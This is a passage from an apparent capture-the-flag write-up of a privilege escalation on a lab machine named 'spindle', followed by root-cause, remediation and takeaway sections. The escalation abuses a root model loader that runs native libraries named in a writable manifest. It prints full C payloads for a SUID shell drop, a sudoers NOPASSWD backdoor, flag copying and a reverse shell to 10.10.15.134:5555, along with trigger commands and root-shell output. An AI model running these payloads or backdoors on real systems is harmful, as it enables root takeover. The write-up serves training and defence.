- The package directory is owned by `litellm` — meaning we can freely drop a malicious `.so` inside it, sail straight past the `inside()` path check, and have it loaded by root. A path-traversal guard is worthless if the attacker can already write inside the path it allows.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

Two root-owned processes stand out: `sysmon` and the custom `spindle` app. Reading the app's source shows its real job is loading an ML model package, and the loader calls `register_custom_ops_library()` on any `.so` path named in `manifest.json`'s `custom_ops` list — loading native code means its constructor runs immediately, as root, with no validation of *what* the library actually does. The only guard in place, `inside()`, checks that the path can't escape the package directory via traversal — it says nothing about whether the content is trustworthy. Since `litellm` owns that directory and the manifest file is directly writable, and a `systemd` path-watcher automatically restarts the root service the instant `manifest.json` changes, we have everything needed: write a malicious `.so`, point `custom_ops` at it, and wait a few seconds for root to load it for us.

#### Step 6 — Privilege Escalation: Exploiting the Model Loader

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Get the root-owned `spindle-model-server` to load an attacker-controlled shared library and turn that into a root shell.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**

> **Attempt 1 — a SUID root shell.** The straightforward move: have the constructor drop a SUID copy of `bash` in `/tmp`.

```c
// evil.c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void pwn(void) {
    setuid(0);
    setgid(0);
    system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
}
```

```bash
litellm@spindle:/tmp$ gcc -shared -fPIC -o /var/lib/spindle/models/current/evil.so /tmp/evil.c
litellm@spindle:/tmp$ python3 -c "
import json
p = '/var/lib/spindle/models/current/manifest.json'
m = json.load(open(p))
m['custom_ops'] = ['evil.so']
json.dump(m, open(p, 'w'), indent=2)
print('Manifest updated! Waiting for root restart...')
"
litellm@spindle:/tmp$ sleep 10
litellm@spindle:/tmp$ /tmp/rootbash -p -c "id; whoami; cat /root/root.txt"
```
- Compile, point the manifest at it, wait for the systemd path-watcher to fire, then try the dropped SUID shell.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
litellm@spindle:/tmp$ ls -la /var/lib/spindle/models/current/evil.so
-rwxr-xr-x 1 litellm litellm 15640 Dec  6 03:11 /var/lib/spindle/models/current/evil.so

litellm@spindle:/tmp$ ls -la /tmp/rootbash
-rwsr-xr-x 1 root root 1540520 Dec  6 03:13 /tmp/rootbash

litellm@spindle:/tmp$ /tmp/rootbash -p -c "id; whoami; cat /root/root.txt"
uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
litellm
cat: /root/root.txt: Permission denied
```

> **Failed path:** `evil.so` is loaded and runs — the constructor clearly fires, since `rootbash` is copied and does get its SUID bit set by root. But executing `/tmp/rootbash -p` still reports `uid=1001`. **Why:** `/tmp` is almost certainly mounted `nosuid`, a very common hardening default — the kernel silently ignores the SUID bit for any binary executed from a `nosuid` filesystem, regardless of the bit itself. **Lesson:** verify mount options (`findmnt /tmp` or `mount | grep /tmp`) before relying on a SUID binary dropped into `/tmp`; if it's `nosuid`, get code to run as root directly inside the already-privileged process instead of trying to leave a privileged artifact behind for later.

> **Attempt 2 — don't rely on the SUID copy, do three things at once from inside root's own process.**

```c
// evil2.c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void pwn(void) {
    setuid(0);
    setgid(0);

    // Plan A: SUID bash (kept for completeness, but see Attempt 1)
    system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");

    // Plan B: NOPASSWD sudoers backdoor
    system("echo 'litellm ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers 2>/dev/null");

    // Plan C: just copy the flag somewhere world-readable
    system("cp /root/root.txt /tmp/root_flag.txt && chmod 644 /tmp/root_flag.txt");
}
```

```bash
litellm@spindle:/tmp$ gcc -shared -fPIC -o /var/lib/spindle/models/current/evil2.so /tmp/evil2.c
litellm@spindle:/tmp$ python3 -c "
import json
p = '/var/lib/spindle/models/current/manifest.json'
m = json.load(open(p))
m['custom_ops'] = ['evil2.so']
json.dump(m, open(p, 'w'), indent=2)
"
litellm@spindle:/tmp$ sleep 10
litellm@spindle:/tmp$ cat /tmp/root_flag.txt 2>/dev/null
```
- `system()` calls made from *inside* the constructor run with the process's own (already root) privileges — that's unaffected by `nosuid`, because no SUID binary is involved at all; only the earlier "drop a SUID file and execute it later" trick was.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
litellm@spindle:/tmp$ ls -la /tmp/rootbash /tmp/root_flag.txt
-rw-r--r-- 1 root root      33 Dec  6 03:17 /tmp/root_flag.txt
-rwsr-xr-x 1 root root 1540520 Dec  6 03:13 /tmp/rootbash

litellm@spindle:/tmp$ cat /tmp/root_flag.txt
8813b98a3e9eab3ed2085fd901ae2c96
```
- 🎉 Root's own `cp` call reads `/root/root.txt` just fine and writes a world-readable copy to `/tmp` — flag captured. The SUID bash copy is still there, still useless, for the same `nosuid` reason as Attempt 1.

> **Attempt 3 — go all the way: an interactive root shell, spawned directly from the constructor.** Since the constructor already runs as root *inside* the privileged process, there's no reason to route through a SUID file at all — just open a socket back to us from there.

```c
// evil3.c
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

__attribute__((constructor))
static void pwn(void) {
    setuid(0);
    setgid(0);

    int sock = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_port = htons(5555);                        // listener port
    addr.sin_addr.s_addr = inet_addr("10.10.15.134");   // attacker tun0 IP

    if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
        dup2(sock, 0);
        dup2(sock, 1);
        dup2(sock, 2);
        execve("/bin/bash", (char*[]){"bash", "-i", NULL}, NULL);
    }
}
```

```bash
litellm@spindle:/tmp$ gcc -shared -fPIC -o /var/lib/spindle/models/current/evil3.so /tmp/evil3.c
litellm@spindle:/tmp$ python3 -c "
import json
p = '/var/lib/spindle/models/current/manifest.json'
m = json.load(open(p))
m['custom_ops'] = ['evil3.so']
json.dump(m, open(p, 'w'), indent=2)
print('Triggered! Waiting for root shell...')
"
litellm@spindle:/tmp$ sleep 10
```

```bash
# second terminal, listener started beforehand
$ rlwrap nc -lvnp 5555
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

```text
listening on [any] 5555 ...
connect to [10.10.15.134] from (UNKNOWN) [10.129.66.39] 37902
bash: cannot set terminal process group (-1): Inappropriate ioctl for device
bash: no job control in this shell
root@spindle:/opt/spindle/model-loader# whoami
root
root@spindle:/opt/spindle/model-loader# id
uid=0(root) gid=0(root) groups=0(root)
root@spindle:/opt/spindle/model-loader# cat /root/root.txt
<redacted>
```
- **Root.** A full interactive root shell, and `root.txt` confirmed.

PWNED!!!

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

The privilege escalation is a textbook case of "a path-traversal guard with no integrity check." `spindle-model-server` runs as root and `dlopen()`s any `.so` named in `manifest.json`'s `custom_ops` array; the moment a shared library loads, its `__attribute__((constructor))` function runs — before any application logic, with whatever privileges the loading process already has. The only defense, `inside()`, only rejects paths that escape the package directory — it never checks the file's contents or origin, so a legitimate-looking file dropped by a low-privileged user who already owns that directory sails straight through.

The first attempt (a SUID `bash` copy) proved the constructor genuinely fires as root — the file gets copied and chmod'd correctly — but running it still returned `uid=1001`, because `/tmp` is mounted `nosuid` and the kernel ignores the SUID bit there regardless of the file's permissions. The fix was to stop relying on a privileged *artifact* left behind for later and instead do everything directly from inside the already-root constructor: the second attempt proved this by having root's own process `cp` the flag to a world-readable file, and the third pushed it all the way to a live, interactive root shell by having the constructor open a reverse-shell socket itself. End to end: a writable model directory plus an unauthenticated native-library loader equals root, the moment you can get anything named in `custom_ops` to sit inside that directory.

### Exploit / Solver Script (full chain summary)

```text
Short chain from start to finish (see the full script per step above):
1. Recon: Langflow 1.10.0 found on spindle.htb (port 80), vhost spindle.htb.
2. Chain CVE-2026-9103 + CVE-2026-8481 (together: CVE-2026-9198): grab a free
   superuser JWT from /api/v1/auto_login, smuggle a reverse shell through the
   unsandboxed exec() in /api/v1/validate/code.
3. Enumerate inside the Langflow container via /proc (ps/ss unavailable);
   find a live LiteLLM master key leaking from PID 1's environment, pointing
   at 172.17.0.1:4000.
4. Exploit CVE-2026-42271 in LiteLLM's /mcp-rest/test/connection endpoint to
   run commands directly on the Docker host — escape the container, land a
   shell as litellm, read user.txt.
5. Enumerate root-owned services; find a writable ML "model" directory whose
   manifest.json controls a native library (custom_ops) that
   spindle-model-server (root) dlopen()s on every file change.
6. Drop a malicious .so whose constructor spawns a reverse shell, rewrite
   manifest.json to point at it, wait for the path-triggered systemd
   restart — catch the shell as root, read root.txt.
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| `ps`, `ss` for process/network enumeration inside the Langflow container | Those binaries simply aren't present in the minimal container image | Fall back to reading `/proc` directly (`/proc/net/tcp`, `/proc/*/cmdline`, `/proc/1/environ`) whenever the usual tools are missing |
| Dropping a SUID copy of `bash` into `/tmp` (`evil.c`) | `/tmp` is mounted `nosuid`; the kernel ignores the SUID bit on any binary executed from a `nosuid` filesystem, so the copied `bash` kept the invoking user's privileges | Check mount options (`findmnt /tmp`, `mount \| grep /tmp`) before relying on a dropped-in SUID binary — and when root code execution is already available (e.g. inside a constructor), act directly from there instead of leaving a privileged artifact for later |
| Sending a fully-formed JSON body to `/mcp-rest/test/connection` on the first try | Guessing the exact field names blind wastes requests and risks tipping off logging/alerting | Send an intentionally empty/invalid body first and read the `422` validation response — it documents the required schema for free |

## 6. Root Cause

Spindle's compromise chain is really three variations on the same mistake: **a privileged process executes something attacker-influenced without checking who's allowed to ask for it.**

1. **Langflow:** a demo-mode convenience flag (`LANGFLOW_AUTO_LOGIN=true`) was left active, handing out valid superuser tokens for free, and a "validate my code" endpoint actually executes that code via `exec()` with no sandbox and no privilege check on the caller. Two independent bugs, each mild on its own, chain into unauthenticated RCE.
2. **LiteLLM / container boundary:** a proxy's master API key lived in a process's live environment variables, readable from inside a different, less-trusted container via `/proc`. The LiteLLM service itself then compounds the problem — an MCP "test connection" feature accepts an arbitrary `command`/`args`/`env` and spawns it on the host with no sandbox, so a leaked key becomes host-level command execution.
3. **Spindle's model loader:** a root-owned systemd service watches a model directory for changes and `dlopen()`s whatever native library a manifest file points it at. The only safety check verifies the *path* can't escape the directory — it never verifies the *content* of the library, and the directory itself is writable by a low-privileged service account. Writable storage plus unvalidated native-code loading, running as root, is a privilege escalation waiting to happen.

The common thread: each service treats "configuration" (a login flag, an MCP server definition, a model manifest) as inherently trustworthy, and none of them separate "who provided this input" from "what privilege level is allowed to act on it."

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Upgrade Langflow past 1.10.0 and disable `LANGFLOW_AUTO_LOGIN` in any non-local deployment; remove or heavily sandbox any endpoint that executes user-supplied code (`validate/code`) | Fix | Low |
| [CRITICAL] Immediate | Upgrade LiteLLM to 1.83.7+ and restrict `/mcp-rest/test/*` to admin-only, authenticated-and-authorized callers, never a bare valid API key | Fix | Low |
| [CRITICAL] Immediate | Verify the integrity (checksum or signature) of any `.so` referenced by `manifest.json` before calling `register_custom_ops_library()`, and reject anything that doesn't match a known-good value | Fix | Medium |
| [HIGH] Short-term | Stop handing long-lived master/admin keys to workloads (containers) that don't strictly need host-wide privileges; use short-lived, scoped keys and a secrets manager instead of baking them into a process's environment | Mitigation | Medium |
| [HIGH] Short-term | Make the model directory (`/var/lib/spindle/models/...`) root-owned and not writable by the `litellm`/service account that only needs to *consume* models, not publish them | Hardening | Medium |
| [MEDIUM] Long-term | Mount `/tmp` (and other world-writable scratch space) `nosuid,noexec` as defense in depth — it didn't stop this chain, but it closed off one easy escalation path on its own | Hardening | Low |
| [MEDIUM] Long-term | Add a code-review checklist item for any feature that executes "configuration" supplied by a different trust boundary (a different container, a lower-privileged user, an external API caller) | Process | Medium |

**Secure code example (integrity check before native-library loading):**

```python
import hashlib

ALLOWED_SHA256 = {
    "b94d27b9934d3e08a52e52d7da7dabfade0bb7e": "approved_op_v1.so",
}

def load_custom_op(library_path):
    digest = hashlib.sha256(open(library_path, "rb").read()).hexdigest()
    if digest not in ALLOWED_SHA256:
        raise PermissionError(f"Refusing to load unverified library: {library_path}")
    opts.register_custom_ops_library(str(library_path))
```

## 8. Key Takeaways

- ✅ A "demo mode" flag that bypasses auth is only safe until it ships somewhere real — treat every such flag as a production risk by default.
- ✅ An endpoint that "validates" code is only safe if it never actually *runs* that code to check it.
- ✅ Secrets in a process's environment variables are readable through `/proc`, even across a container boundary — don't assume environment variables are a safe place to store long-lived credentials.
- ✅ An MCP (or any plugin/connector) interface that lets a caller define an arbitrary command to run is a remote command execution primitive by design, not by bug — gate it accordingly.
- ✅ A path-traversal check (`inside()`) is not a content/integrity check — never assume "the path is safe" means "the file is safe."
- ✅ `nosuid` on `/tmp` quietly defeats the classic "drop a SUID binary" trick — know your mount options, and prefer acting directly from an already-privileged context (like a loaded library's constructor) over leaving a privileged artifact behind.
- ✅ Reading a `422` validation error is a legitimate, fast way to reverse-engineer an undocumented API's required schema.

## 9. Short Timeline

| Time (relative) | Activity |
|---|---|
| 00:00 | `nmap` scan, vhost discovery, identify Langflow 1.10.0 |
| 00:10 | Confirm CVE-2026-9198 chain (`auto_login` + `validate/code`), get superuser token |
| 00:20 | Reverse shell as `user` inside the Langflow container |
| 00:30 | `/proc` enumeration leaks a live LiteLLM master key |
| 00:40 | Exploit CVE-2026-42271 against LiteLLM, escape to the host as `litellm` |
| 00:45 | Read `user.txt` |
| 00:55 | Identify the writable model directory and the insecure `custom_ops` loader |
| 01:10 | Failed SUID-bash attempt (`evil.so`) — blocked by `nosuid` on `/tmp` |
| 01:20 | Root-owned `cp` captures `root.txt` via `evil2.so` |
| 01:25 | Full interactive root shell via `evil3.so` |

## References

1. IBM. *Langflow OSS Security Update Advisory (CVE-2026-9198)*. 2026. https://www.ibm.com/support/pages/node/7278927 — accessed 2026-12-06
2. NVD. *CVE-2026-9198 Detail*. 2026. https://nvd.nist.gov/vuln/detail/CVE-2026-9198 — accessed 2026-12-06
3. Safe Security. *CVE-2026-9198 | Critical Unauthenticated RCE in IBM Langflow OSS*. 2026. https://safe.security/resources/blog/langflow-remote-code-execution/ — accessed 2026-12-06
4. NVD. *CVE-2026-42271 Detail*. 2026. https://nvd.nist.gov/vuln/detail/cve-2026-42271 — accessed 2026-12-06
5. GitHub / BerriAI. *LiteLLM Security Advisory GHSA-v4p8-mg3p-g94g*. 2026. https://github.com/BerriAI/litellm/security/advisories/GHSA-v4p8-mg3p-g94g — accessed 2026-12-06
6. Debian Security Tracker. *CVE-2026-123158 (OpenSSH musl password-auth bypass)*. 2026. https://security-tracker.debian.org/tracker/CVE-2026-123158 — accessed 2026-12-06
7. Ubuntu Security Notices. *USN-9159-1: nginx vulnerabilities*. 2026-11-19. https://ubuntu.com/security/notices/USN-9159-1 — accessed 2026-12-06
8. CWE terms referenced: CWE-287 (Improper Authentication), CWE-94 (Code Injection), CWE-78 (OS Command Injection), CWE-427/CWE-668 (Untrusted Search Path / Exposure to Wrong Control Sphere — native library loading), CWE-732 (Incorrect Permission Assignment for Critical Resource)
